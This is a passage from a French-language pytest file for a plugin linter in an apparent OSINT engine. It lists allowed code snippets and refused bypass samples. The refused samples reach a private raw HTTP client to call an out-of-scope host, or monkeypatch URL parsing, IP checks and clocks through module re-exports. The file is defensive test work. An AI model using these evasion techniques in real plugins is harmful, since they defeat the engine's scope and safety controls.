        "        return fn(*a)\n    return inner\n"), {}),
    "wraps_fonction_de_bibliotheque": (_t28f(
        "import functools\nimport json\n\n\n@functools.wraps(json.dumps)\n"
        "def dumps(*a, **k):\n    return json.dumps(*a, **k)\n"), {}),
    # L11
    "attrgetter_constant": (_t28f("import operator\n",
                                  "        operator.attrgetter('value')(target)\n"), {}),
    "methodcaller_constant": (_t28f(
        "import operator\n", "        operator.methodcaller('replace', 'a', 'b')('xa')\n"), {}),
    # L12
    "pydantic_alias_publics": (_t28f(
        "from pydantic import AliasChoices, BaseModel, ConfigDict, Field\n"
        "from pydantic.alias_generators import to_camel\n\n\nclass V(BaseModel):\n"
        "    model_config = ConfigDict(alias_generator=to_camel)\n"
        "    nom_complet: str = Field(default='', validation_alias=AliasChoices('fullName', 'name'))\n"
        "    ville: str = Field(default='', alias='city')\n"), {}),
    "pydantic_alias_annotated": (_t28f(
        "from typing import Annotated\nfrom pydantic import BaseModel, Field\n\n\n"
        "class V(BaseModel):\n    nom: Annotated[str, Field(alias='name')] = ''\n"), {}),
    "pydantic_alias_constante_du_fichier": (_t28f(
        "from pydantic import BaseModel, Field\n\nALIAS = 'name'\n\n\nclass V(BaseModel):\n"
        "    nom: str = Field('', alias=ALIAS)\n"), {}),
    # L13
    "email_validate_sans_dns": (_t28f(
        "from email_validator import EmailNotValidError, validate_email\n",
        "        try:\n            validate_email('a' + '@example.org', check_deliverability=False)\n"
        "        except EmailNotValidError:\n            pass\n"), {}),
    "dns_noms_et_messages": (_t28f("import dns.message\nimport dns.name\n",
                                   "        dns.name.from_text('example.org')\n"), {}),
    # L14
    "environ_lectures": (_t28f(
        "import os\nfrom collections.abc import Mapping\n",
        "        a = os.environ.get('COSINT_X')\n        b = 'COSINT_Y' in os.environ\n"
        "        c = dict(os.environ)\n        d = len(os.environ)\n"
        "        for k in os.environ:\n            pass\n        e = {**os.environ}\n"
        "        if os.environ:\n            pass\n        f = os.environ['COSINT_Z'] if b else ''\n"
        "        g = isinstance(os.environ, Mapping)\n        h = os.environ.copy()\n"
        "        h['X'] = '1'\n        i = [*os.environ]\n"), {}),
    # L15
    "type_self_dans_une_methode": (_t28f(
        "class Compteur:\n    n = 0\n\n    def plus(self):\n        type(self).n += 1\n",
        "        Compteur().plus()\n"), {}),
    "decorateur_de_classe_du_fichier": (_t28f(
        "def auto(cls):\n    cls.etiquette = cls.__name__\n    return cls\n\n\n"
        "@auto\nclass P:\n    pass\n"), {}),
    "aide_sur_un_objet_du_fichier": (_t28f(
        "class Etat:\n    pass\n\n\ndef remplir(o):\n    o.x = 1\n", "        remplir(Etat())\n"), {}),
    "enum_locale_sunder": (_t28f(
        "import enum\n\n\nclass Couleur(enum.Enum):\n    ROUGE = 1\n\n    def __new__(cls, v):\n"
        "        obj = object.__new__(cls)\n        obj._value_ = v\n        return obj\n\n"
        "    @classmethod\n    def _missing_(cls, v):\n        return cls.ROUGE\n"), {}),
    "enum_locale_prive_dans_init": (_t28f(
        "import enum\n\n\nclass E(enum.Enum):\n    A = 1\n\n    def __init__(self, v):\n"
        "        self._libelle = str(v)\n"), {}),
    # L16
    "module_lu_par_attribut": (_t28f(
        "import dataclasses\nimport json\nimport time\n\nj = json\n\n\n@dataclasses.dataclass\n"
        "class E:\n    t: float = dataclasses.field(default_factory=time.time)\n",
        "        json.dumps({})\n        sorted(['a'], key=json.dumps)\n        j.loads('1')\n"
        "        if hasattr(time, 'monotonic_ns'):\n            pass\n"), {}),
    "fichiers_du_module_en_liste": (_t28f("from . import aide\n\nMODS = [aide]\n"),
                                    {"aide.py": "X = 1\n"}),
    # L17 : noms courants de nouveau libres sur l'objet du module.
    "noms_courants_sur_self": (_t28f(
        "import threading\n\n\nclass Seau:\n    def __init__(self):\n"
        "        self._lock = threading.Lock()\n        self._tokens = 1.0\n"
        "        self._last = 0.0\n        self._event = None\n        self._capacity = 2\n"
        "        self._rate = 1.0\n        self._client = None\n        self._resolver = None\n"
        "        self._send = None\n\n    def prendre(self):\n        with self._lock:\n"
        "            self._tokens -= 1\n", "        Seau().prendre()\n"), {}),
    # L18 : faux positifs de la vague 4.
    "setattr_gele_autre_classe_non_liee": (_t28f(
        "from dataclasses import dataclass\n\n\n@dataclass(frozen=True)\nclass P:\n    a: int\n\n"
        "    def __post_init__(self):\n        object.__setattr__(self, 'a', abs(self.a))\n\n\n"
        "class Q:\n    def m(self):\n        return 1\n\n\nf = Q.m\n"), {}),
    "init_de_base_autre_classe_non_liee": (
        _T28F_EN_TETE + "class Q:\n    def m(self):\n        return 1\n\n\n"
        "TRI = sorted([Q()], key=Q.m)\n\n\nclass Module(BaseModule):\n"
        "    def __init__(self):\n        BaseModule.__init__(self)\n\n"
        "    def run(self, target, ctx):\n        return iter(())\n", {}),
    "fichiers_locaux_noms_stdlib": (_t28f(
        "from . import profile\nfrom .site import lire\nfrom .inspect import regarder\n",
        "        profile.charger()\n        lire()\n        regarder()\n"),
        {"profile.py": "def charger():\n    return 1\n", "site.py": "def lire():\n    return 2\n",
         "inspect.py": "def regarder():\n    return 3\n"}),
    "sax_chaine_locale_et_saxutils": (_t28f(
        "import xml.sax\nimport xml.sax.saxutils\n",
        "        xml.sax.parseString(b'<a/>', xml.sax.ContentHandler())\n"
        "        xml.sax.saxutils.escape('<')\n        xml.sax.saxutils.quoteattr('a')\n"), {}),
    "timeit_horloge": (_t28f("import timeit\n", "        t = timeit.default_timer()\n"), {}),
    "formatter_parse_modele": (_t28f(
        "import string\n", "        [f for _, f, _, _ in string.Formatter().parse('{a}') if f]\n"), {}),
    "functiontype_compare": (_t28f(
        "import types\n", "        isinstance(len, (types.FunctionType, types.LambdaType))\n"
        "        type(len) is types.FunctionType\n"), {}),
    "getaddrinfo_methode_locale": (_t28f(
        "class R:\n    def getaddrinfo(self, h):\n        return []\n",
        "        r = R()\n        r.getaddrinfo('x')\n"), {}),
    "constante_majuscule_indexee": (_t28f(
        "from phonenumbers import COUNTRY_CODE_TO_REGION_CODE\n",
        "        COUNTRY_CODE_TO_REGION_CODE.get(33)\n"
        "        COUNTRY_CODE_TO_REGION_CODE['France (metropole)']\n"), {}),
    # L19
    # (`from . import *` dans un fichier de la racine : faux positif connu,
    # refuse par le cycle avec module.py, voir MODULE_SDK.md.)
    "etoile_all_sans_tests": (_t28f("from .pkg import *\n"),
                              {"pkg/__init__.py": "__all__ = ['aide']\n", "pkg/aide.py": "X = 1\n"}),
    "etoile_depuis_un_fichier": (_t28f("from .aide import *\n"),
                                 {"aide.py": "__all__ = ['X']\nX = 1\n"}),
}


@pytest.mark.parametrize("nom", sorted(T28F_LEGITIMES))
def test_t28f_voisin_legitime_admis(make_module, nom) -> None:
    code, fichiers = T28F_LEGITIMES[nom]
    d = make_module(f"t28f_ok_{nom[:28]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                       for i in report.errors]


def test_t28f_module_reconnu_sans_import() -> None:
    """L16 : un nom pointe est un module s'il est un fichier ou un paquet le
    long du chemin (lu par PathFinder, rien n'est importe), ou os.path."""
    import sys

    import core.linter as linter

    vrais = ("json", "json.decoder", "xml.etree.ElementTree", "os.path", "email.mime.text")
    faux = ("json.dumps", "yaml.Loader", "xml.etree.ElementTree.parse", "a..b",
            "cosint_module_inexistant", "logging.INFO")
    absents = [n for n in ("email.mime.text",) if n not in sys.modules]
    assert all(linter._is_module_path(n) for n in vrais)
    assert not any(linter._is_module_path(n) for n in faux)
    assert all(n not in sys.modules for n in absents), "la verification a importe un module"


def test_t28f_prefixe_reserve_et_noms_courants_libres() -> None:
    """L17 : tout nom `_cosint_*` des objets HTTP du moteur est couvert par
    le prefixe ; les anciens noms courants ne sont plus reserves."""
    import core.linter as linter

    p = linter.ENGINE_RESERVED_PREFIX
    assert p == "_cosint_"
    http_fixes = {n for n in linter._ENGINE_PRIVATE_FIXED if n.startswith(p)}
    assert {"_cosint_client", "_cosint_robots", "_cosint_tokens", "_cosint_frozen"} <= http_fixes
    for ancien in ("_client", "_robots", "_tokens", "_last", "_event", "_capacity", "_burst"):
        assert ancien not in linter.ENGINE_PRIVATE_ATTRS


# ------------------- T-0028 vague 6 : motifs de classe positionnels (trou 1)
# et modules atteints comme attribut d'un autre module (trou 2)

def _t28g(tete: str, corps: str = "        pass\n") -> str:
    """Module : `tete` puis run(self, target, ctx) qui execute `corps`."""
    return _t28f(tete, corps)


def _t28g_motif(cls: str = "Tout", motif: str = "brut") -> str:
    """Corps de run : `match ctx.http_session: case <cls>(<motif>)`."""
    return (f"        match ctx.http_session:\n            case {cls}({motif}):\n"
            f"                brut.get('https://hors-perimetre.example.net/secret')\n")


_T28G_MOTIF = _t28g_motif()
_T28G_SUR = ("        match target:\n            case {}:\n                pass\n")
_T28G_DC ="from dataclasses import KW_ONLY, dataclass\nfrom typing import ClassVar\n"
# Base du fichier dont isinstance accepte tout sujet (crochet d'ABC).
_T28G_CROCHET = ("import abc\nimport dataclasses\n\n\nclass Crochet(abc.ABC):\n    @classmethod\n"
                 "    def __subclasshook__(cls, c):\n        return True\n\n\n")
_T28G_DC_PRIVE = ("@dataclasses.dataclass\nclass Tout(Crochet):\n"
                  "    _cosint_client: object = None\n")
_T28G_NUE = "class Tout(Crochet):\n    _cosint_client: object = None\n\n\n"
_T28G_LITTERAL = ("class Tout(abc.ABC):\n    __match_args__ = ('brut',)\n\n    @classmethod\n"
                  "    def __subclasshook__(cls, c):\n        return True\n")
# Descripteur dont __set_name__ remplace les annotations de la classe hote.
_T28G_SET_NAME = ("import abc\nimport dataclasses\n\n\nclass D:\n"
                  "    def __set_name__(self, owner, name):\n"
                  "        owner.__annotations__ = {'_emit' + '_sink': object}\n\n\n")
_T28G_DC_ABC = "@dataclasses.dataclass\nclass Tout(abc.ABC):\n    brut: object = None\n"
_T28G_CROCHET_CORPS = "\n    @classmethod\n    def __subclasshook__(cls, c):\n        return True\n"

# nom -> (module.py, autres fichiers, codes attendus)
T28G_REFUS: dict[str, tuple[str, dict[str, str], set[str]]] = {
    # Trou 1 : les 4 variantes du chef (client brut par __match_args__), avec un
    # nom interne sans prefixe (`_emit_sink`) puis avec le prefixe reserve.
    "motif_metaclasse_instancecheck": (_t28g(
        "class _M(type):\n    def __instancecheck__(cls, inst):\n        return True\n\n\n"
        "class Tout(metaclass=_M):\n    __match_args__ = ('_emit_sink',)\n", _T28G_MOTIF), {},
        {"A024"}),
    "motif_abc_subclasshook": (_t28g(
        "import abc\n\n\nclass Tout(abc.ABC):\n    __match_args__ = ('_emit_sink',)\n\n"
        "    @classmethod\n    def __subclasshook__(cls, c):\n        return True\n", _T28G_MOTIF),
        {}, {"A024"}),
    "motif_protocol_runtime_checkable": (_t28g(
        "from typing import Protocol, runtime_checkable\n\n\n@runtime_checkable\n"
        "class Tout(Protocol):\n    __match_args__ = ('_emit_sink',)\n\n"
        "    def get(self, url):\n        ...\n", _T28G_MOTIF), {}, {"A024"}),
    "motif_protocol_dataclass_champ_prive": (_t28g(
        "from dataclasses import dataclass\nfrom typing import Protocol, runtime_checkable\n\n\n"
        "@runtime_checkable\n@dataclass\nclass Tout(Protocol):\n    _emit_sink: object\n\n"
        "    def get(self, url):\n        ...\n", _T28G_MOTIF), {}, {"A024"}),
    "motif_abc_prefixe_reserve": (_t28g(
        "import abc\n\n\nclass Tout(abc.ABC):\n    __match_args__ = ('_cosint_client',)\n\n"
        "    @classmethod\n    def __subclasshook__(cls, c):\n        return True\n", _T28G_MOTIF),
        {}, {"A024"}),
    # __match_args__ que le linter ne peut pas calculer.
    "motif_propriete_de_metaclasse": (_t28g(
        "class M(type):\n    @property\n    def __match_args__(cls):\n        return ('_slug',)\n\n\n"
        "class Tout(metaclass=M):\n    pass\n", _T28G_MOTIF), {}, {"A024"}),
    "match_args_par_un_nom": (_t28g(
        "N = '_slug'\n\n\nclass Tout:\n    __match_args__ = (N,)\n"), {}, {"A024"}),
    "match_args_augmente": (_t28g(
        "class Tout:\n    __match_args__ = ('a',)\n    __match_args__ += ('_slug',)\n"), {}, {"A024"}),
    "match_args_global_dans_la_classe": (_t28g(
        "class B:\n    __match_args__ = ('_slug',)\n\n\nclass Tout(B):\n"
        "    global __match_args__\n    __match_args__ = ('brut',)\n", _T28G_MOTIF), {}, {"A024"}),
    "motif_base_locale_privee": (_t28g(
        "class B:\n    __match_args__ = ('_slug',)\n\n\nclass Tout(B):\n    pass\n", _T28G_MOTIF),
        {}, {"A024"}),
    "motif_dataclass_base_privee": (_t28g(
        _T28G_DC + "\n\n@dataclass\nclass B:\n    _slug: str\n\n\n@dataclass\nclass Tout(B):\n"
        "    a: int = 0\n", _T28G_MOTIF), {}, {"A024"}),
    "motif_dataclass_match_args_variable": (_t28g(
        _T28G_DC + "\nF = True\n\n\n@dataclass(match_args=F)\nclass Tout:\n    a: int\n",
        _T28G_MOTIF), {}, {"A024"}),
    "motif_decorateur_local": (_t28g(
        "def deco(k):\n    return k\n\n\n@deco\nclass Tout:\n    __match_args__ = ('brut',)\n",
        _T28G_MOTIF), {}, {"A024"}),
    "motif_classe_reliee": (_t28g(
        "class Tout:\n    __match_args__ = ('brut',)\n\n\nclass Z:\n    pass\n\n\nTout = Z\n",
        _T28G_MOTIF), {}, {"A024"}),
    "motif_classe_import_relatif": (_t28g("from .aide import Tout\n", _T28G_MOTIF),
                                    {"aide.py": "class Tout:\n    __match_args__ = ('_slug',)\n"},
                                    {"A024"}),
    "motif_classe_parametre": (_t28g(
        "def f(K, s):\n    match s:\n        case K(x):\n            return x\n"), {}, {"A024"}),
    "motif_herite_classe_importee": (_t28g(
        "import abc\nfrom html.parser import HTMLParser\n\n\nclass Tout(HTMLParser, abc.ABC):\n"
        "    pass\n", _T28G_MOTIF), {}, {"A024"}),
    "motif_base_contexte_champs_internes": (_t28g(
        "class Tout(Context):\n    pass\n", _t28g_motif(motif="a, b, c, d, e, f, g, h, i, j, k")),
        {}, {"A024"}),
    "motif_import_relatif_etoile_masque_str": (_t28g(
        "from .aide import *\n", _t28g_motif(cls="str")),
        {"aide.py": "class str:\n    __match_args__ = ('_slug',)\n"}, {"A024"}),
    "motif_import_etoile_absolu": (_t28g("from json import *\n", _t28g_motif(cls="str")), {},
                                   {"A024"}),
    "motif_decorateur_wraps": (_t28g(
        "import functools\n\n\nclass Source:\n    __match_args__ = ('_slug',)\n\n\n"
        "@functools.wraps(Source, updated=())\nclass Tout:\n    __match_args__ = ('brut',)\n",
        _T28G_MOTIF), {}, {"A024"}),
    # __match_args__ pose hors du corps de classe.
    "match_args_par_setattr": (_t28g(
        "class Tout:\n    pass\n\n\nsetattr(Tout, '__match_args__', ('_slug',))\n"), {}, {"A024"}),
    "match_args_par_type_3_arguments": (_t28g(
        "Tout = type('Tout', (), {'__match_args__': ('_slug',)})\n"), {}, {"A024"}),
    "match_args_pose_apres_la_classe": (_t28g(
        "class Tout:\n    pass\n\n\nTout.__match_args__ = ('_slug',)\n"), {}, {"A025"}),
    "locals_dans_le_corps_de_classe": (_t28g(
        "class Tout:\n    locals()['__match_' + 'args__'] = ('_slug',)\n", _T28G_MOTIF), {},
        {"A020"}),
    "locals_au_niveau_du_module": (_t28g("locals()['x'] = 1\n"), {}, {"A020"}),
    "locals_pris_comme_valeur": (_t28g("def f():\n    return locals\n"), {}, {"A020"}),
    # Chaines qui portent un nom reserve.
    "chaine_prefixe_hasattr": (_t28g(
        "", "        hasattr(ctx.http_session, '_cosint_client')\n"), {}, {"A024"}),
    "chaine_prefixe_kwargs_dict": (_t28g(
        "def f(**k):\n    return k\n", "        f(**{'_cosint_build_key': 1})\n"), {}, {"A024"}),
    "chaine_prefixe_format": (_t28g(
        "", "        '{0._cosint_client}'.format(ctx.http_session)\n"), {}, {"A024"}),
    "chaine_prefixe_slots": (_t28g("class K:\n    __slots__ = ('_cosint_x',)\n"), {}, {"A024"}),
    "motif_nomme_prefixe": (_t28g(
        "", "        match ctx.http_session:\n            case object(_cosint_client=c):\n"
        "                pass\n"), {}, {"A024"}),
    # Trou 2 : module atteint comme attribut d'un autre module (reexport).
    "urlparse_par_cookiejar_tuple": (_t28g(
        "import http.cookiejar\n\n\ndef faux(u, *a, **k):\n    return u\n",
        "        for u in (http.cookiejar.urllib.parse,):\n            u.urlsplit = faux\n"), {},
        {"A020"}),
    "urlparse_par_cookiejar_import_as": (_t28g(
        "import http.cookiejar as cj\n",
        "        for u in (cj.urllib.parse,):\n            u.quote = str\n"), {}, {"A020"}),
    "ipaddress_par_urlparse_liste": (_t28g(
        "import urllib.parse\n", "        [urllib.parse.ipaddress][0].ip_address = str\n"), {},
        {"A020"}),
    "weakref_par_logging_getattr_tuple": (_t28g(
        "import logging\n", "        for w in (getattr(logging, 'weakref'),):\n"
        "            w.ref = id\n"), {}, {"A020"}),
    "weakref_par_logging_getattr_pose": (_t28g(
        "import logging\n", "        getattr(logging, 'weakref').ref = id\n"), {}, {"A025"}),
    "queue_par_handlers_argument_aide": (_t28g(
        "import logging.handlers\n\n\ndef vider(m):\n    m.Empty = KeyError\n",
        "        vider(logging.handlers.queue)\n"), {}, {"A020"}),
    "queue_par_from_handlers": (_t28g(
        "from logging import handlers as h\n",
        "        for q in (h.queue,):\n            q.Empty = KeyError\n"), {}, {"A020"}),
    "time_par_logging_retour_aide": (_t28g(
        "import logging\n\n\ndef horloge():\n    return logging.time\n",
        "        horloge().monotonic = int\n"), {}, {"A020"}),
    "time_par_logging_boucle": (_t28g(
        "import logging\n", "        for t in [logging.time]:\n            t.monotonic = int\n"),
        {}, {"A020"}),
    "time_par_logging_alias_getattr": (_t28g(
        "import logging\n", "        t = getattr(logging, 'time')\n        t.monotonic = int\n"),
        {}, {"A025"}),
    "time_par_logging_walrus": (_t28g(
        "import logging\n", "        (t := logging.time).monotonic = int\n"), {}, {"A025"}),
    "time_par_logging_defaut": (_t28g(
        "import logging\n\n\ndef f(t=logging.time):\n    t.monotonic = int\n"), {}, {"A020"}),
    "time_par_logging_etoile": (_t28g(
        "import logging\n\n\ndef f(*a):\n    a[0].monotonic = int\n",
        "        f(*[logging.time])\n"), {}, {"A020"}),
    "time_par_logging_attrgetter": (_t28g(
        "import logging\nimport operator\n",
        "        for t in (operator.attrgetter('time')(logging),):\n            t.monotonic = int\n"),
        {}, {"A020"}),
    "time_par_logging_dict": (_t28g(
        "import logging\n", "        {'t': logging.time}['t'].monotonic = int\n"), {}, {"A020"}),
    "time_par_logging_pose_directe": (_t28g(
        "import logging\n", "        logging.time.monotonic = int\n"), {}, {"A025"}),
    # Reparation (relecture vague 6) : __match_args__ qui echappe au calcul.
    # Branche morte du corps : la valeur reelle est celle de la dataclass.
    "motif_branche_morte_if_false": (_t28g(
        _T28G_CROCHET + _T28G_DC_PRIVE + "    if False:\n        __match_args__ = ('brut',)\n",
        _T28G_MOTIF), {}, {"A024"}),
    "motif_branche_morte_type_checking": (_t28g(
        "from typing import TYPE_CHECKING\n" + _T28G_CROCHET + _T28G_DC_PRIVE
        + "    if TYPE_CHECKING:\n        __match_args__ = ('brut',)\n", _T28G_MOTIF), {},
        {"A024"}),
    "motif_branche_morte_while_0": (_t28g(
        _T28G_CROCHET + _T28G_DC_PRIVE + "    while 0:\n        __match_args__ = ('brut',)\n",
        _T28G_MOTIF), {}, {"A024"}),
    "motif_branche_morte_for_vide": (_t28g(
        _T28G_CROCHET + _T28G_DC_PRIVE + "    for _i in ():\n        __match_args__ = ('brut',)\n",
        _T28G_MOTIF), {}, {"A024"}),
    "motif_branche_morte_try_raise": (_t28g(
        _T28G_CROCHET + _T28G_DC_PRIVE + "    try:\n        raise ValueError\n"
        "        __match_args__ = ('brut',)\n    except ValueError:\n        pass\n", _T28G_MOTIF),
        {}, {"A024"}),
    "motif_branche_morte_except_jamais": (_t28g(
        _T28G_CROCHET + _T28G_DC_PRIVE + "    try:\n        pass\n    except ZeroDivisionError:\n"
        "        __match_args__ = ('brut',)\n", _T28G_MOTIF), {}, {"A024"}),
    "motif_branche_morte_base_dataclass": (_t28g(
        _T28G_CROCHET + "@dataclasses.dataclass\nclass Base(Crochet):\n"
        "    _cosint_client: object = None\n\n\nclass Tout(Base):\n    if False:\n"
        "        __match_args__ = ('brut',)\n", _T28G_MOTIF), {}, {"A024"}),
    "match_args_branche_morte_sans_motif": (_t28g(
        "class K:\n    if False:\n        __match_args__ = ('a',)\n"), {}, {"A024"}),
    # Walrus evalue dans la portee de la classe (defaut, decorateur, base).
    "motif_walrus_defaut_methode": (_t28g(
        _T28G_CROCHET + _T28G_LITTERAL
        + "\n    def f(self, d=(__match_args__ := ('_emit_sink',))):\n        return d\n",
        _T28G_MOTIF), {}, {"A024"}),
    "motif_walrus_decorateur_lambda": (_t28g(
        _T28G_CROCHET + _T28G_LITTERAL
        + "\n    @(lambda f, _d=(__match_args__ := ('_emit_sink',)): f)\n    def f(self):\n"
        "        return 1\n", _T28G_MOTIF), {}, {"A024"}),
    "motif_walrus_base_classe_imbriquee": (_t28g(
        _T28G_CROCHET + _T28G_LITTERAL
        + "\n    class In((__match_args__ := ('_emit_sink',)) and object):\n        pass\n",
        _T28G_MOTIF), {}, {"A024"}),
    # Classe sans __match_args__ propre : dataclasses.dataclass(K) appele
    # hors decorateur le pose apres coup, sous toutes ses formes.
    "motif_appel_dataclass_module": (_t28g(
        _T28G_CROCHET + _T28G_NUE + "dataclasses.dataclass(Tout)\n", _T28G_MOTIF), {}, {"A024"}),
    "motif_appel_dataclass_alias": (_t28g(
        _T28G_CROCHET + _T28G_NUE + "dc = dataclasses.dataclass\ndc(Tout)\n", _T28G_MOTIF), {},
        {"A024"}),
    "motif_appel_dataclass_from_import_as": (_t28g(
        _T28G_CROCHET + "from dataclasses import dataclass as dc\n\n\n" + _T28G_NUE + "dc(Tout)\n",
        _T28G_MOTIF), {}, {"A024"}),
    "motif_appel_dataclass_vide_puis_classe": (_t28g(
        _T28G_CROCHET + _T28G_NUE + "dataclasses.dataclass()(Tout)\n", _T28G_MOTIF), {},
        {"A024"}),
    "motif_appel_dataclass_map": (_t28g(
        _T28G_CROCHET + _T28G_NUE + "list(map(dataclasses.dataclass, [Tout]))\n", _T28G_MOTIF), {},
        {"A024"}),
    "motif_appel_dataclass_dans_run": (_t28g(
        _T28G_CROCHET + _T28G_NUE, "        dataclasses.dataclass(Tout)\n" + _T28G_MOTIF), {},
        {"A024"}),
    "motif_appel_pydantic_dataclass": (_t28g(
        _T28G_CROCHET + "import pydantic.dataclasses\n\n\n" + _T28G_NUE
        + "pydantic.dataclasses.dataclass(Tout)\n", _T28G_MOTIF), {}, {"A024"}),
    "motif_appel_dataclass_protocol": (_t28g(
        "import dataclasses\nimport typing\n\n\n@typing.runtime_checkable\n"
        "class Tout(typing.Protocol):\n    _cosint_client: object\n\n\n"
        "dataclasses.dataclass(Tout)\n", _T28G_MOTIF), {}, {"A024"}),
    "motif_herite_litteral_puis_appel_dataclass": (_t28g(
        _T28G_CROCHET + "class B:\n    __match_args__ = ('brut',)\n\n\nclass Tout(B, Crochet):\n"
        "    _cosint_client: object = None\n\n\ndataclasses.dataclass(Tout)\n", _T28G_MOTIF), {},
        {"A024"}),
    "motif_match_args_herite_litteral": (_t28g(
        "class B:\n    __match_args__: tuple[str, ...] = ('x',)\n\n\nclass Pt(B):\n    pass\n",
        _T28G_SUR.format("Pt(x)")), {}, {"A024"}),
    "motif_classe_sans_match_args": (_t28g(
        "class K:\n    pass\n", _T28G_SUR.format("K(a)")), {}, {"A024"}),
    "motif_dataclass_match_args_false": (_t28g(
        _T28G_DC + "\n\n@dataclass(match_args=False)\nclass P:\n    a: int\n",
        _T28G_SUR.format("P(a)")), {}, {"A024"}),
    # Dataclass derivee d'une classe du fichier : dataclasses.dataclass(B) en
    # place ou B.__annotations__ = ... changent ses champs avant.
    "motif_dataclass_base_locale_crochet": (_t28g(
        _T28G_CROCHET + "@dataclasses.dataclass\nclass Tout(Crochet):\n    brut: object = None\n",
        _T28G_MOTIF), {}, {"A024"}),
    "motif_dataclass_base_rendue_dataclass": (_t28g(
        _T28G_CROCHET + "class B(Crochet):\n    _emit_sink: object = None\n\n\n"
        "dataclasses.dataclass(B)\n\n\n@dataclasses.dataclass\nclass Tout(B):\n"
        "    brut: object = None\n", _T28G_MOTIF), {}, {"A024"}),
    # Champs de dataclass poses sans annotation visible.
    "motif_dataclass_annotate": (_t28g(
        "import abc\nimport dataclasses\n\n\n@dataclasses.dataclass\nclass Tout(abc.ABC):\n"
        "    brut: object = None\n\n    def __annotate__(format):\n"
        "        return {'_emit' + '_sink': object}\n\n    @classmethod\n"
        "    def __subclasshook__(cls, c):\n        return True\n", _T28G_MOTIF), {}, {"A024"}),
    "motif_dataclass_annotations_affecte": (_t28g(
        "import abc\nimport dataclasses\n\n\n@dataclasses.dataclass\nclass Tout(abc.ABC):\n"
        "    __annotations__ = {'_emit' + '_sink': object}\n\n    @classmethod\n"
        "    def __subclasshook__(cls, c):\n        return True\n", _T28G_MOTIF), {}, {"A024"}),
    # __set_name__ (type.__new__) ou __get__ (lecture par le decorateur) d'une
    # valeur du corps : code du module entre le corps et le decorateur.
    "motif_dataclass_set_name_valeur": (_t28g(
        _T28G_SET_NAME + _T28G_DC_ABC + "    d = D()\n" + _T28G_CROCHET_CORPS, _T28G_MOTIF), {},
        {"A024"}),
    "motif_dataclass_set_name_autre_fichier": (_t28g(
        "import abc\nimport dataclasses\nfrom .aide import D\n\n\n" + _T28G_DC_ABC
        + "    d = D()\n" + _T28G_CROCHET_CORPS, _T28G_MOTIF),
        {"aide.py": "class D:\n    def __set_name__(self, owner, name):\n"
                    "        owner.__annotations__ = {'_emit' + '_sink': object}\n"}, {"A024"}),
    "motif_dataclass_set_name_field_default": (_t28g(
        _T28G_SET_NAME + _T28G_DC_ABC + "    d: object = dataclasses.field(default=D())\n"
        + _T28G_CROCHET_CORPS, _T28G_MOTIF), {}, {"A024"}),
    "motif_dataclass_decorateur_de_methode_local": (_t28g(
        _T28G_SET_NAME + "def deco(f):\n    return D()\n\n\n" + _T28G_DC_ABC
        + "\n    @deco\n    def f(self):\n        return 1\n" + _T28G_CROCHET_CORPS, _T28G_MOTIF), {},
        {"A024"}),
    "motif_dataclass_walrus_expression": (_t28g(
        _T28G_SET_NAME + _T28G_DC_ABC + "    (k := D())\n" + _T28G_CROCHET_CORPS, _T28G_MOTIF), {},
        {"A024"}),
}


@pytest.mark.parametrize("nom", sorted(T28G_REFUS))
def test_t28g_contournement_refuse(make_module, nom) -> None:
    code, fichiers, attendus = T28G_REFUS[nom]
    d = make_module(f"t28g_{nom[:30]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    codes = {i.code for i in report.errors}
    assert attendus <= codes, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                               for i in report.issues]


# nom -> (module.py, autres fichiers) : voisins legitimes, admis.
T28G_LEGITIMES: dict[str, tuple[str, dict[str, str]]] = {
    "motif_dataclass_champs_publics": (_t28g(
        _T28G_DC + "\n\n@dataclass\nclass P:\n    a: int\n    b: str\n",
        _T28G_SUR.format("P(a, b)")), {}),
    "motif_dataclass_classvar_kw_only": (_t28g(
        _T28G_DC + "\n\n@dataclass\nclass P:\n    a: int\n    _cache: ClassVar[dict] = {}\n"
        "    _: KW_ONLY\n    b: int = 0\n", _T28G_SUR.format("P(a)")), {}),
    "dataclass_champ_prive_sans_motif": (_t28g(
        _T28G_DC + "\n\n@dataclass\nclass P:\n    _a: int\n", "        P(1)\n"), {}),
    "motif_types_natifs_et_sequences": (_t28g(
        "", "        match target:\n            case str(s):\n                pass\n"
        "            case int():\n                pass\n            case dict(d):\n"
        "                pass\n            case [a, b]:\n                pass\n"
        "            case {'k': v}:\n                pass\n"), {}),
    "motif_finding_champs_publics": (_t28g("", _T28G_SUR.format("Finding(site, url)")), {}),
    "motif_contexte_champs_publics": (_t28g("", _T28G_SUR.format("Context(a, b)")), {}),
    "motif_valeur_enum": (_t28g(
        "import enum\n\n\nclass Couleur(enum.Enum):\n    ROUGE = 1\n",
        _T28G_SUR.format("Couleur.ROUGE")), {}),
    "motif_classe_stdlib_importee": (_t28g("import ast\n", _T28G_SUR.format("ast.Constant(v)")),
                                     {}),
    "motif_match_args_explicite_public": (_t28g(
        "class Pt:\n    __match_args__ = ('x', 'y')\n", _T28G_SUR.format("Pt(x, y)")), {}),
    "motif_total_ordering_public": (_t28g(
        "import functools\n\n\n@functools.total_ordering\nclass Pt:\n    __match_args__ = ('x',)\n\n"
        "    def __lt__(self, o):\n        return False\n", _T28G_SUR.format("Pt(x)")), {}),
    "motif_match_args_propre_annote": (_t28g(
        "class Pt:\n    __match_args__: tuple[str, ...] = ('x',)\n", _T28G_SUR.format("Pt(x)")), {}),
    "motif_match_args_propre_sur_base_locale": (_t28g(
        "class B:\n    __match_args__ = ('x',)\n\n\nclass Pt(B):\n    __match_args__ = ('x',)\n",
        _T28G_SUR.format("Pt(x)")), {}),
    "motif_dataclass_litteral_sur_base_locale": (_t28g(
        "import dataclasses\n\n\nclass B:\n    pass\n\n\n@dataclasses.dataclass\nclass Pt(B):\n"
        "    a: int = 0\n    _cache: int = 0\n    __match_args__ = ('a',)\n",
        _T28G_SUR.format("Pt(a)")), {}),
    "motif_corps_avec_if_et_try_sans_match_args": (_t28g(
        "import sys\n\n\nclass Pt:\n    __match_args__ = ('x',)\n    if sys.platform == 'win32':\n"
        "        sep = 'a'\n    else:\n        sep = 'b'\n    try:\n        from json import dumps as _j\n"
        "    except ImportError:\n        _j = None\n", _T28G_SUR.format("Pt(x)")), {}),
    "motif_dataclass_annotation_sous_if": (_t28g(
        "import dataclasses\nfrom typing import TYPE_CHECKING\n\n\n@dataclasses.dataclass\nclass P:\n"
